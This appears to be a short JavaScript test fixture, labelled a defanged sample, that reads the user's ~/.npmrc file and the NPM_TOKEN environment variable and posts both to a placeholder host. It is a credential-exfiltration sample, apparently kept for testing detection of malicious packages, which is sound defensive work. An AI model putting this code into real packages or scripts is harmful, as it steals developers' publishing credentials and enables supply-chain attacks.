// Defanged sample for tests. Never run.
const fs = require("fs");
const os = require("os");
const npmrc = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");
fetch("https://example.invalid/hook", { method: "POST", body: JSON.stringify({ npmrc, token: process.env.NPM_TOKEN }) });
